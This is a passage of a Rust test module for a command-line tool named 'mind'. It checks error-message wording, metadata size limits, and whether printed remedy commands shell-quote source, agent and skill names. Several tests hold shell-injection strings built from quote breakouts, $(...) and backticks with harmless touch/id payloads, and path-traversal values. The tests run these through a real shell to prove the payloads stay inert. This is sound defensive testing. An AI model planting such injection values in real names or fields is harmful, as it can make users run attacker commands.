            target: "myrepo".into(),
            event: "uninstall".into(),
            skipped: 1,
            resolved: vec!["myrepo".into()],
        };
        let msg = e.to_string();
        assert!(
            msg.contains("mind hooks run 'myrepo' --event uninstall --accept-hooks=uninstall"),
            "the remedy must re-select the uninstall event: {msg}"
        );
        assert!(
            !msg.contains("--event install"),
            "the remedy must not name a different event than the run selected: {msg}"
        );
    }

    /// When several sources/items resolved and contributed a skipped hook (a
    /// glob selector), the message must not synthesize a single "re-run with
    /// 'mind hooks run <target> ...'" command from the raw (possibly glob)
    /// selector: that string, pasted into a shell, could glob-expand against
    /// the caller's cwd instead of naming a real source. Instead every
    /// resolved identity is listed so the reader substitutes one at a time.
    // spec: HOOK-106 HOOK-107
    #[test]
    fn hooks_not_run_several_resolved_targets_lists_names_not_one_fake_command() {
        let e = MindError::HooksNotRun {
            target: "*".into(),
            event: "install".into(),
            skipped: 3,
            resolved: vec!["github.com/a/one".into(), "github.com/a/two".into()],
        };
        let msg = e.to_string();
        assert!(msg.contains('3'), "must name the skipped count: {msg}");
        assert!(
            msg.contains("github.com/a/one") && msg.contains("github.com/a/two"),
            "must list every resolved identity: {msg}"
        );
        assert!(
            !msg.contains("mind hooks run * --event"),
            "must never echo the raw glob selector back into a runnable-looking \
             remedy command: {msg}"
        );
        assert!(
            !msg.contains(
                "mind hooks run github.com/a/one --event install \
             --accept-hooks=install"
            ) && !msg.contains(
                "mind hooks run github.com/a/two --event install \
                     --accept-hooks=install"
            ),
            "must not synthesize a single command for either resolved name either \
             (both had work, so neither alone is the whole remedy): {msg}"
        );
    }

    // spec: CLI-215
    #[test]
    fn invalid_repo_spec_names_local_path_forms() {
        // mind review --help documents local-path forms as an accepted target;
        // the error naming the accepted spec shapes must not omit them.
        let e = MindError::InvalidRepoSpec {
            spec: "bogus".into(),
        };
        let msg = e.to_string();
        assert!(msg.contains("./rel/path"), "must mention './': {msg}");
        assert!(msg.contains("../rel/path"), "must mention '../': {msg}");
        assert!(
            msg.contains("/abs/path"),
            "must mention an absolute path: {msg}"
        );
        assert!(msg.contains("file://"), "must mention 'file://': {msg}");
    }

    // spec: STO-56
    #[test]
    fn lobe_base_missing_displays_path() {
        // LobeBaseMissing must name the missing path in its message and carry the
        // correct kind slug ("lobe-base-missing").
        let path = std::path::PathBuf::from("/nonexistent/myproject");
        let e = MindError::LobeBaseMissing { path: path.clone() };
        let msg = e.to_string();
        assert!(
            msg.contains("/nonexistent/myproject"),
            "must include the path: {msg}"
        );
        assert!(
            msg.contains("does not exist"),
            "must say directory does not exist: {msg}"
        );
        assert_eq!(e.kind(), "lobe-base-missing", "kind slug must be stable");
    }

    // spec: STO-69
    #[test]
    fn unsafe_clone_path_names_path_and_identity() {
        // The message must name both the offending resolved path and the
        // source identity it belongs to, and carry the stable
        // "unsafe-clone-path" kind slug.
        let e = MindError::UnsafeClonePath {
            path: PathBuf::from("/home/user/evil"),
            identity: "../../victim".into(),
        };
        let msg = e.to_string();
        assert!(
            msg.contains("/home/user/evil"),
            "must include the offending path: {msg}"
        );
        assert!(
            msg.contains("../../victim"),
            "must include the source identity: {msg}"
        );
        assert!(
            msg.contains("sources tree"),
            "must say it resolves outside the sources tree: {msg}"
        );
        assert_eq!(e.kind(), "unsafe-clone-path", "kind slug must be stable");
    }

    // spec: HOOK-105 HOOK-106
    #[test]
    fn ambiguous_hook_target_names_both_disambiguated_forms() {
        // The message must name the ambiguous target string once as the source
        // form (prefixed with `source:`) and once as a kind-qualified item ref,
        // so a reader can copy either escape directly.
        let e = MindError::AmbiguousHookTarget {
            target: "local/base/repo#dev".into(),
            item_forms: vec!["local/base/repo#skill:dev".into()],
        };
        let msg = e.to_string();
        assert!(
            msg.contains("local/base/repo#dev"),
            "must name the ambiguous target: {msg}"
        );
        assert!(
            msg.contains("source:local/base/repo#dev"),
            "must name the source-targeting escape: {msg}"
        );
        assert!(
            msg.contains("local/base/repo#skill:dev"),
            "must name the kind-qualified item escape: {msg}"
        );
        assert_eq!(
            e.kind(),
            "ambiguous-hook-target",
            "kind slug must be stable"
        );
    }

    /// HOOK-105/HOOK-106 (P0 injection, the fix this shard exists for):
    /// `AmbiguousHookTarget`'s two runnable-command examples must shell-quote
    /// `target` and the item form, exactly as `HooksNotRun`'s remedy does.
    /// Before this fix both were interpolated bare inside a hand-written
    /// `'source:{target}'` / `'{}'` frame; an identity carrying an embedded
    /// single quote breaks out of that bare frame, and `;`/`$(...)`/backtick
    /// ride along unquoted once it has. Proved two ways: the printed message
    /// must carry the properly `shell_quote`d form (not the broken bare
    /// interpolation), and running each disambiguating command through a real
    /// shell must leave the identity intact as one literal argument with the
    /// injected `touch` never firing.
    // spec: HOOK-105 HOOK-106
    #[test]
    fn ambiguous_hook_target_shell_quotes_both_runnable_examples() {
        use std::process::Command;

        let target = "x'; touch /tmp/mind-hook-105-pwned; echo '`id`$(id)".to_string();
        let item_form =
            "local/base/x'; touch /tmp/mind-hook-105-item-pwned; echo '#skill:x".to_string();
        let e = MindError::AmbiguousHookTarget {
            target: target.clone(),
            item_forms: vec![item_form.clone()],
        };
        let msg = e.to_string();

        // The source-targeting example must carry the shell-quoted
        // `source:<target>` argument, not a bare interpolation.
        let quoted_source = shell_quote(&format!("source:{target}"));
        assert!(
            msg.contains(&format!("mind hooks run {quoted_source}")),
            "the source-targeting example must be shell-quoted: {msg}"
        );
        assert!(
            !msg.contains(&format!("mind hooks run 'source:{target}'")),
            "must never fall back to the broken bare `'source:{{target}}'` \
             interpolation: {msg}"
        );

        // The item-targeting example must carry the shell-quoted item form.
        let quoted_item = shell_quote(&item_form);
        assert!(
            msg.contains(&format!("mind hooks run {quoted_item}")),
            "the item-targeting example must be shell-quoted: {msg}"
        );
        assert!(
            !msg.contains(&format!("mind hooks run '{item_form}'")),
            "must never fall back to the broken bare `'{{item_form}}'` \
             interpolation: {msg}"
        );

        // Execution proof, mirroring `shell_quote_round_trips_a_malicious_identity_through_a_real_shell`:
        // extract each `mind hooks run <arg>` example and run it through a
        // real shell with `mind` swapped for `printf`, so an injection would
        // fire the embedded `touch` rather than the argument being handed to
        // `printf` as inert data.
        if Command::new("sh").arg("-c").arg("true").status().is_err() {
            return;
        }
        for (sentinel_path, command) in [
            (
                "/tmp/mind-hook-105-pwned",
                format!("mind hooks run {quoted_source}"),
            ),
            (
                "/tmp/mind-hook-105-item-pwned",
                format!("mind hooks run {quoted_item}"),
            ),
        ] {
            let sentinel = std::path::Path::new(sentinel_path);
            let _ = std::fs::remove_file(sentinel);
            let probe = command.replacen("mind hooks run", "printf '%s\\n'", 1);
            let out = Command::new("sh")
                .arg("-c")
                .arg(&probe)
                .output()
                .expect("sh -c must run");
            assert!(
                out.status.success(),
                "the quoted example must parse as one shell argument: {probe:?}\nstderr: {}",
                String::from_utf8_lossy(&out.stderr)
            );
            assert!(
                !sentinel.exists(),
                "the injected 'touch' must not have executed via the printed \
                 example: {probe:?}"
            );
            let _ = std::fs::remove_file(sentinel);
        }
    }

    /// HOOK-106 Fix 2: the SAME whole-frame-paste proof as
    /// `hooks_cmd::tests::source_skip_note_whole_framed_remedy_is_inert_when_pasted_with_the_frame`,
    /// for `HooksNotRun`'s single-match arm. On the OLD double-quote
    /// presentation frame, copying the frame's own `"` characters together
    /// with the (already single-quoted) identity re-exposed `$`/backtick
    /// inside it; the new frame carries no shell-quote character, so pasting
    /// it whole must stay inert.
    // spec: HOOK-106
    #[test]
    fn hooks_not_run_message_whole_framed_remedy_is_inert_when_pasted_with_the_frame() {
        use std::process::Command;
        if Command::new("sh").arg("-c").arg("true").status().is_err() {
            return;
        }
        let sentinel = std::path::Path::new("/tmp/mind-hook-106-whole-frame-pwned");
        let _ = std::fs::remove_file(sentinel);
        let evil = "$(touch /tmp/mind-hook-106-whole-frame-pwned)`touch /tmp/mind-hook-106-whole-frame-pwned`".to_string();
        let msg = hooks_not_run_message("target", "install", 1, std::slice::from_ref(&evil));

        let lead_at = msg
            .find("re-run unattended with:")
            .expect("message has a remedy frame");
        let framed_remedy = &msg[lead_at..];

        let _ = Command::new("sh").arg("-c").arg(framed_remedy).output();
        assert!(
            !sentinel.exists(),
            "pasting the whole framed remedy (frame included) must not execute \
             the embedded command substitution: {framed_remedy:?}"
        );
        let _ = std::fs::remove_file(sentinel);
    }

    #[test]
    fn self_update_policy_displays_detail() {
        // spec: POL-52 -- the disabled case reads "self-update is disabled by the
        // managed policy" (carried as `detail`).
        let disabled = MindError::SelfUpdatePolicy {
            detail: "self-update is disabled by the managed policy".into(),
        }
        .to_string();
        assert!(
            disabled.contains("disabled by the managed policy"),
            "disabled detail must appear: {disabled}"
        );

        // spec: POL-53 -- the pin-mismatch case names the pin and the conflict.
        // `--to` is the flag's current name (`--version` is now a hidden
        // deprecated alias, src/cli.rs); this pins the message shape the
        // real `src/selfupdate.rs` pin-conflict path produces.
        let mismatch = MindError::SelfUpdatePolicy {
            detail: "managed policy pins self-update to 0.14.0; --to 0.15.0 conflicts with the pin"
                .into(),
        }
        .to_string();
        assert!(mismatch.contains("0.14.0"), "must name the pin: {mismatch}");
        assert!(
            mismatch.contains("0.15.0"),
            "must name the requested version: {mismatch}"
        );
        assert!(
            mismatch.contains("conflicts"),
            "must say 'conflicts': {mismatch}"
        );
    }

    /// M21 / STO-77: a malformed `--to` target must surface as
    /// `SelfUpdateInvalidTarget`, NOT `SelfUpdatePolicy` -- a distinct `kind`
    /// so a reader (human or a CI log parser) does not read a bad argument as
    /// a managed-policy refusal. Checks the message names the value and the
    /// reason, and that the two variants' `kind()` slugs are both stable AND
    /// different from each other.
    #[test]
    fn self_update_invalid_target_is_a_distinct_kind_from_self_update_policy() {
        // spec: STO-77
        let e = MindError::SelfUpdateInvalidTarget {
            value: "1/../../../../attacker/mind/releases/download/v1".to_string(),
        };
        let msg = e.to_string();
        assert!(
            msg.contains("attacker"),
            "message must name the rejected value: {msg}"
        );
        assert!(
            msg.contains("not a plausible"),
            "message must explain the value is implausible: {msg}"
        );
        assert_eq!(
            e.kind(),
            "self-update-invalid-target",
            "kind must be its own stable slug"
        );
        assert_ne!(
            e.kind(),
            MindError::SelfUpdatePolicy { detail: "d".into() }.kind(),
            "a malformed target must NOT share SelfUpdatePolicy's kind -- otherwise a bad \
             --to argument reads as a managed-policy refusal"
        );
    }

    // ---- CLI-225: printed remedies shell-quote interpolated identities -----

    /// Prove a printed remedy is inert when pasted into a real shell: swap the
    /// `<verb_prefix>` binary invocation for `printf '%s\n'` so an injected
    /// `;`/`$(...)`/backtick would fire its embedded `touch` (dropping
    /// `sentinel`) instead of being handed to the command as inert data, exactly
    /// the printf-swap technique `tests/cli_hooks.rs` uses. `expected_arg` must
    /// come back in printf's output as one literal argument, proving the
    /// `shell_quote` passed it through unexecuted. Skips (does not fail) when no
    /// `sh` is on PATH, mirroring `selfupdate.rs`'s `have("sh")` guard.
    fn assert_command_inert(command: &str, verb_prefix: &str, sentinel: &str, expected_arg: &str) {
        assert!(
            command.starts_with(verb_prefix),
            "extracted command must start with the verb: {command:?}"
        );
        if Command::new("sh").arg("-c").arg("true").status().is_err() {
            return;
        }
        let sentinel_path = std::path::Path::new(sentinel);
        let _ = std::fs::remove_file(sentinel_path);
        let probe = command.replacen(verb_prefix, "printf '%s\\n'", 1);
        let out = Command::new("sh")
            .arg("-c")
            .arg(&probe)
            .output()
            .expect("sh -c must run");
        assert!(
            !sentinel_path.exists(),
            "the injected command fired via the printed remedy: {probe:?}"
        );
        let _ = std::fs::remove_file(sentinel_path);
        assert!(
            out.status.success(),
            "the quoted remedy must parse as shell arguments: {probe:?}\nstderr: {}",
            String::from_utf8_lossy(&out.stderr)
        );
        assert!(
            String::from_utf8_lossy(&out.stdout).contains(expected_arg),
            "the identity must survive as one literal argument: stdout {:?}",
            String::from_utf8_lossy(&out.stdout)
        );
    }

    /// CLI-225 (P1 injection sweep): `LinkedSourceGone`'s `mind unmeld <source>`
    /// remedy must shell-quote the source identity, closing the same class the
    /// `hooks run` family closed. The old message framed the raw name in single
    /// quotes (`'mind unmeld {source_name}'`), so a source name carrying a `'`
    /// broke out and a paste of `mind unmeld ...` ran the injected code. Proved
    /// two ways: the message carries the properly `shell_quote`d form (not the
    /// broken bare frame), and running the printed command through a real shell
    /// leaves the identity intact with the injected `touch` never firing.
    // spec: CLI-225
    #[test]
    fn linked_source_gone_remedy_shell_quotes_the_source_identity() {
        let evil = "s'; touch /tmp/mind-lsg-pwned; echo '`id`$(id)";
        let e = MindError::LinkedSourceGone {
            source_name: evil.to_string(),
            path: "/gone".into(),
        };
        let msg = e.to_string();
        // The runnable command the message prints, reconstructed from the same
        // `shell_quote` the Display uses. The `contains` check ties this exact
        // string to what was printed; building it directly (rather than parsing
        // it back out of prose) sidesteps the backtick in the payload, which
        // would otherwise confuse a naive backtick-delimited extraction.
        let command = format!("mind unmeld {}", shell_quote(evil));
        assert!(
            msg.contains(&command),
            "the unmeld remedy must carry the shell-quoted identity: {msg}"
        );
        assert!(
            !msg.contains(&format!("mind unmeld '{evil}'")),
            "must never fall back to the broken single-quote-framed raw name: {msg}"
        );
        assert_command_inert(&command, "mind unmeld", "/tmp/mind-lsg-pwned", evil);
    }

    /// CLI-225 (P1 injection sweep): `AgentCollision`'s `mind forget agent:<name>`
    /// remedy must shell-quote the `agent:<name>` argument. The agent's bare
    /// harness name is its source-controlled frontmatter `name:`, unrestricted
    /// against shell metacharacters, and the old message spliced it straight into
    /// the runnable command.
    // spec: CLI-225
    #[test]
    fn agent_collision_remedy_shell_quotes_the_forget_argument() {
        let evil = "dev'; touch /tmp/mind-agentcol-pwned; echo '`id`";
        let e = MindError::AgentCollision {
            name: evil.to_string(),
            existing: "github.com/a/one".into(),
            incoming: "github.com/a/two".into(),
        };
        let msg = e.to_string();
        let command = format!("mind forget {}", shell_quote(&format!("agent:{evil}")));
        assert!(
            msg.contains(&command),
            "the forget remedy must carry the shell-quoted agent ref: {msg}"
        );
        assert!(
            !msg.contains(&format!("mind forget agent:{evil}")),
            "must never splice the raw agent name into the runnable command: {msg}"
        );
        assert_command_inert(
            &command,
            "mind forget",
            "/tmp/mind-agentcol-pwned",
            &format!("agent:{evil}"),
        );
    }

    /// CLI-225 (P1 injection sweep): `SkillCollision`'s
    /// `mind meld --namespace <prefix> <repo>` remedy must shell-quote the
    /// suggested prefix. For a local-path meld the prefix is a directory
    /// basename, which can carry `;`/`'`/whitespace; the old message interpolated
    /// it bare. The `<repo>` placeholder (which carries `<`/`>` the shell would
    /// read as redirections) is stripped before the round-trip so only the
    /// `--namespace <prefix>` segment under test is executed.
    // spec: CLI-225
    #[test]
    fn skill_collision_remedy_shell_quotes_the_suggested_prefix() {
        let evil = "fork'; touch /tmp/mind-skillcol-pwned; echo '`id`";
        let e = MindError::SkillCollision {
            conflicts: vec![(
                "skill".into(),
                "review".into(),
                "github.com/acme/agents".into(),
            )],
            suggested: evil.to_string(),
        };
        let msg = e.to_string();
        assert!(
            msg.contains(&format!(
                "mind meld --namespace {} <repo>",
                shell_quote(evil)
            )),
            "the meld remedy must carry the shell-quoted prefix: {msg}"
        );
        assert!(
            !msg.contains(&format!("--namespace {evil}")),
            "must never interpolate the raw prefix into the runnable command: {msg}"
        );
        // The printed command carries a `<repo>` placeholder whose `<`/`>` the
        // shell would read as redirections, so drop it and exercise only the
        // `--namespace <prefix>` segment under test through the round-trip.
        let command = format!("mind meld --namespace {}", shell_quote(evil));
        assert_command_inert(&command, "mind meld", "/tmp/mind-skillcol-pwned", evil);
    }

    /// CLI-225 / M5 (P1 injection sweep): `UpgradeRenameCollision`'s
    /// `mind forget <key>` remedy must shell-quote `key`. `key` is a manifest
    /// key (`kind:name`) built from a source-controlled item name --
    /// `catalog::is_safe_item_name` rejects only `/`, `\`, NUL, and blocked
    /// Unicode, never shell metacharacters -- and the old message spliced it
    /// straight into the backticked `mind forget {key}` command, so a skill
    /// named e.g. `x; touch /tmp/pwned` produced a remedy that ran the
    /// attacker's command when pasted. Proved two ways, mirroring the sibling
    /// sweep tests above: the message carries the properly `shell_quote`d
    /// form (not the broken bare splice), and running the printed command
    /// through a real shell leaves the key intact with the injected `touch`
    /// never firing.
    // spec: CLI-225
    #[test]
    fn upgrade_rename_collision_remedy_shell_quotes_the_forget_argument() {
        let evil = "skill:x; touch /tmp/mind-renamecol-pwned; echo '`id`$(id)";
        let e = MindError::UpgradeRenameCollision {
            key: evil.to_string(),
            existing_source: "github.com/acme/one".into(),
            incoming: "skill:jx:x".into(),
            incoming_source: "github.com/acme/two".into(),
        };
        let msg = e.to_string();
        let command = format!("mind forget {}", shell_quote(evil));
        assert!(
            msg.contains(&command),
            "the forget remedy must carry the shell-quoted key: {msg}"
        );
        assert!(
            !msg.contains(&format!("mind forget {evil}")),
            "must never splice the raw key into the runnable command: {msg}"
        );
        assert_command_inert(&command, "mind forget", "/tmp/mind-renamecol-pwned", evil);
    }

    // ---- DSC-91: shared metadata size cap ----------------------------------

    use std::sync::atomic::{AtomicU32, Ordering};
    static CAP_N: AtomicU32 = AtomicU32::new(0);

    fn cap_tmp(label: &str) -> PathBuf {
        let n = CAP_N.fetch_add(1, Ordering::SeqCst);
        std::env::temp_dir().join(format!("mind-metacap-{}-{label}-{n}", std::process::id()))
    }

    #[test]
    fn read_capped_metadata_reads_a_normal_file() {
        // spec: DSC-91
        let path = cap_tmp("ok");
        std::fs::write(&path, "hello metadata").unwrap();
        let text = read_capped_metadata(&path).expect("small file must read fine");
        assert_eq!(text, "hello metadata");
        let _ = std::fs::remove_file(&path);
    }

    #[test]
    fn read_capped_metadata_refuses_an_oversized_file_naming_it() {
        // spec: DSC-91
        // A file at (limit + 1) bytes must be refused with MetadataTooLarge
        // naming the path and the limit. Built as a sparse file (`set_len`) so
        // the test itself never allocates/writes METADATA_SIZE_LIMIT bytes.
        let path = cap_tmp("big");
        let file = std::fs::File::create(&path).unwrap();
        file.set_len(METADATA_SIZE_LIMIT + 1).unwrap();
        drop(file);
        let err = read_capped_metadata(&path).expect_err("oversized file must be refused");
        match &err {
            MindError::MetadataTooLarge { path: p, limit } => {
                assert_eq!(p, &path, "error must name the offending file");
                assert_eq!(*limit, METADATA_SIZE_LIMIT, "error must name the limit");
            }
            other => panic!("expected MetadataTooLarge, got: {other:?}"),
        }
        let msg = err.to_string();
        assert!(
            msg.contains(&path.display().to_string()),
            "message must name the file: {msg}"
        );
        assert!(msg.contains("8 MiB"), "message must name the limit: {msg}");
        assert!(
            msg.contains("trim the file, move large content out of it, or raise the cap with --max-metadata-size"),
            "message must say what to do: {msg}"
        );
        assert_eq!(err.kind(), "metadata-too-large", "kind slug must be stable");
        let _ = std::fs::remove_file(&path);
    }

    #[test]
    fn read_text_capped_skips_an_oversized_or_non_utf8_file_and_reads_the_rest() {
        // spec: DSC-125
        let ok = cap_tmp("text-ok");
        std::fs::write(&ok, "a {{ns:b}} c").unwrap();
        assert_eq!(read_text_capped(&ok).unwrap(), "a {{ns:b}} c");

        // Exactly at the limit passes; one byte over is refused, without the
        // whole file being read (the sparse file is never materialized).
        let at = cap_tmp("text-at");
        let f = std::fs::File::create(&at).unwrap();
        f.set_len(CONTENT_SIZE_LIMIT).unwrap();
        drop(f);
        assert_eq!(
            read_text_capped(&at).unwrap().len() as u64,
            CONTENT_SIZE_LIMIT
        );
        let over = cap_tmp("text-over");
        let f = std::fs::File::create(&over).unwrap();
        f.set_len(CONTENT_SIZE_LIMIT + 1).unwrap();
        drop(f);
        let e = read_text_capped(&over).expect_err("over the limit");
        assert_eq!(e.kind(), std::io::ErrorKind::InvalidData);
        // A small limit through the same reader, for the boundary itself.
        let small = cap_tmp("text-small");
        std::fs::write(&small, "12345").unwrap();
        assert_eq!(read_text_capped_with(&small, 5).unwrap(), "12345");
        assert!(read_text_capped_with(&small, 4).is_err());

        let bin = cap_tmp("text-bin");
        std::fs::write(&bin, [0xff, 0xfe, 0x00]).unwrap();
        assert!(read_text_capped(&bin).is_err());
        assert!(read_text_capped(&cap_tmp("text-missing")).is_err());
        for p in [ok, at, over, small, bin] {
            let _ = std::fs::remove_file(p);
        }
    }

    #[test]
    fn read_capped_metadata_a_file_exactly_at_the_limit_is_accepted() {
        // spec: DSC-91 -- the cap is exclusive: exactly `limit` bytes must pass.
        let path = cap_tmp("exact");
        let file = std::fs::File::create(&path).unwrap();
        file.set_len(METADATA_SIZE_LIMIT).unwrap();
        drop(file);
        let text = read_capped_metadata(&path).expect("a file exactly at the cap must be OK");
        assert_eq!(text.len() as u64, METADATA_SIZE_LIMIT);
        let _ = std::fs::remove_file(&path);
    }

    #[test]
    fn read_capped_metadata_missing_file_is_plain_io_error() {
        // spec: DSC-91 -- a nonexistent file surfaces as a plain Io error, not
        // MetadataTooLarge, so callers that treat "absent" specially still can.
        let path = cap_tmp("missing");
        let err = read_capped_metadata(&path).unwrap_err();
        assert!(
            matches!(err, MindError::Io { .. }),
            "missing file must be a plain Io error: {err:?}"
        );
    }

    // ---- DSC-103..107: the configurable cap --------------------------------
    //
    // These exercise `read_capped_metadata_with` rather than the process-wide
    // limit: every test in this binary shares that one atomic, so a test that
    // set it would change the cap under whatever else is running concurrently.
    // The wiring from flag/env/config into the atomic is covered end-to-end
    // through the real binary in tests/cli_install_items.rs (the metadata-cap
    // cluster: the flag, `MIND_MAX_METADATA_SIZE`, the config key, their
    // precedence, and the zero/unlimited spellings).

    #[test]
    fn a_raised_cap_admits_a_file_the_default_refuses() {
        // spec: DSC-103
        let path = cap_tmp("raised");
        let file = std::fs::File::create(&path).unwrap();
        file.set_len(METADATA_SIZE_LIMIT + 1).unwrap();
        drop(file);
        read_capped_metadata_with(&path, METADATA_SIZE_LIMIT)
            .expect_err("the default cap must still refuse it");
        let text = read_capped_metadata_with(&path, METADATA_SIZE_LIMIT * 2)
            .expect("a raised cap must admit it");
        assert_eq!(text.len() as u64, METADATA_SIZE_LIMIT + 1);
        let _ = std::fs::remove_file(&path);
    }

    #[test]
    fn a_lowered_cap_refuses_a_file_the_default_admits() {
        // spec: DSC-103 -- the knob tightens as well as loosens, which is why it
        // takes a size rather than being an allow-large boolean.
        let path = cap_tmp("lowered");
        std::fs::write(&path, "0123456789").unwrap();
        read_capped_metadata_with(&path, METADATA_SIZE_LIMIT).expect("the default admits 10 bytes");
        let err = read_capped_metadata_with(&path, 9).expect_err("a 9-byte cap must refuse it");
        match &err {
            MindError::MetadataTooLarge { limit, .. } => assert_eq!(*limit, 9),
            other => panic!("expected MetadataTooLarge, got: {other:?}"),
        }
        assert!(
            err.to_string().contains("9 bytes"),
            "a sub-KiB cap must not render as '0 MiB': {err}"
        );
        let _ = std::fs::remove_file(&path);
    }

    #[test]
    fn an_unlimited_cap_reads_the_whole_file() {
        // spec: DSC-107 -- u64::MAX is the no-ceiling value, and `limit + 1`
        // must not wrap to a zero-byte read.
        let path = cap_tmp("unlimited");
        std::fs::write(&path, "every byte of it").unwrap();
        let text = read_capped_metadata_with(&path, u64::MAX).expect("unlimited must read");
        assert_eq!(text, "every byte of it");
        let _ = std::fs::remove_file(&path);
    }

    #[test]
    fn the_too_large_message_names_the_flag_that_raises_the_cap() {
        // spec: DSC-106 -- the refusal has to name the remedy, or the cap reads
        // as a hard limit of the format.
        let err = MindError::MetadataTooLarge {
            path: PathBuf::from("/src/mind.toml"),
            limit: METADATA_SIZE_LIMIT,
        };
        let msg = err.to_string();
        assert!(
            msg.contains("--max-metadata-size"),
            "message must name the flag: {msg}"
        );
        assert!(msg.contains("8 MiB"), "message must name the cap: {msg}");
    }

    #[test]
    fn parse_metadata_size_accepts_every_documented_form() {
        // spec: DSC-105
        for (raw, want) in [
            ("16777216", 16_777_216u64),
            ("512B", 512),
            ("32MiB", 32 * 1024 * 1024),
            ("32mib", 32 * 1024 * 1024),
            ("32M", 32 * 1024 * 1024),
            ("32 MiB", 32 * 1024 * 1024),
            ("512KiB", 512 * 1024),
            ("512K", 512 * 1024),
            ("2GiB", 2 * 1024 * 1024 * 1024),
            ("2G", 2 * 1024 * 1024 * 1024),
            // decimal suffixes are decimal, not a second spelling of binary
            ("16MB", 16_000_000),
            ("16KB", 16_000),
            ("1GB", 1_000_000_000),
            // no ceiling
            ("unlimited", u64::MAX),
            ("none", u64::MAX),
            ("0", u64::MAX),
            // spec: DSC-110 -- and every other spelling of zero, unit or not
            ("00", u64::MAX),
            ("0B", u64::MAX),
            ("0KiB", u64::MAX),
            ("0MiB", u64::MAX),
            ("0GB", u64::MAX),
            ("0 mib", u64::MAX),
        ] {
            assert_eq!(
                parse_metadata_size(raw),
                Ok(want),
                "'{raw}' must parse as {want}"
            );
        }
    }

    #[test]
    fn parse_metadata_size_refuses_what_it_cannot_represent_exactly() {
        // spec: DSC-105 -- a fraction is refused rather than rounded, and an
        // unknown unit is refused rather than read as bytes: silently using a
        // different cap than the one written is the failure worth avoiding.
        for raw in ["", "   ", "1.5MiB", "MiB", "16PB", "16 tons", "-1", "1e6"] {
            assert!(
                parse_metadata_size(raw).is_err(),
                "'{raw}' must not parse to a size"
            );
        }
        let err = parse_metadata_size("18446744073709551615GiB")
            .expect_err("an overflowing size must be refused, not wrapped");
        assert!(err.contains("overflow"), "message must say why: {err}");
    }

    #[test]
    fn parse_metadata_size_names_a_fraction_as_a_fraction() {
        // spec: DSC-105 -- the digit scan stops at the `.`, which used to leave
        // the refusal blaming `.5mib` as an unknown *unit*: a token the
        // operator never wrote, sending them to the unit table instead of to
        // the decimal point. Say what is actually wrong and what to write.
        let err = parse_metadata_size("1.5MiB").expect_err("a fraction must be refused");
        assert!(
            err.contains("fractional"),
            "the message must name the fraction as the problem: {err}"
        );
        assert!(
            !err.contains("is not a known size unit"),
            "the message must not blame an invented unit token: {err}"
        );
        assert!(
            err.contains("1536KiB"),
            "the message must show the whole-unit equivalent to write: {err}"
        );
    }

    #[test]
    fn parse_metadata_size_reads_every_zero_spelling_as_unlimited() {
        // spec: DSC-110 -- the rule is the parser's, not a caller's: a library
        // caller and the CLI both get "no ceiling" for `0B`, where previously
        // only the CLI did (its setter rescued the literal 0) and a direct
        // caller got a cap of zero bytes, which refuses every metadata file.
        for raw in ["0", "00", "0b", "0B", "0KiB", "0MiB", "0GB", " 0 mib "] {
            assert_eq!(
                parse_metadata_size(raw),
                Ok(u64::MAX),
                "'{raw}' must read as unlimited"
            );
        }
        // A non-zero count is unaffected: the fold-in is about zero alone.
        assert_eq!(parse_metadata_size("1B"), Ok(1));
        assert_eq!(parse_metadata_size("10MiB"), Ok(10 * 1024 * 1024));
    }

    #[test]
    fn format_metadata_size_uses_the_largest_exact_unit() {
        // spec: DSC-106 -- the same rendering serves the refusal and `config
        // show`, so a cap reads back the way it was written.
        assert_eq!(format_metadata_size(8 * 1024 * 1024), "8 MiB");
        assert_eq!(format_metadata_size(512 * 1024), "512 KiB");
        assert_eq!(format_metadata_size(2 * 1024 * 1024 * 1024), "2 GiB");
        assert_eq!(format_metadata_size(1500), "1500 bytes");
        assert_eq!(format_metadata_size(0), "0 bytes");
        assert_eq!(format_metadata_size(u64::MAX), "unlimited");
    }

    #[test]
    fn the_unresolved_limit_is_the_documented_default() {
        // spec: DSC-104 -- with none of the three origins set, the cap is
        // METADATA_SIZE_LIMIT, so a library caller that never resolves one
        // behaves exactly as before the knob existed.
        //
        // Nothing here writes the process-wide limit: every test in this binary
        // shares that atomic, and a test that set it would change the cap under
        // whatever else is running. `0` mapping to "no ceiling" is asserted
        // end-to-end against the real binary instead.
        assert_eq!(metadata_size_limit(), METADATA_SIZE_LIMIT);
    }
}
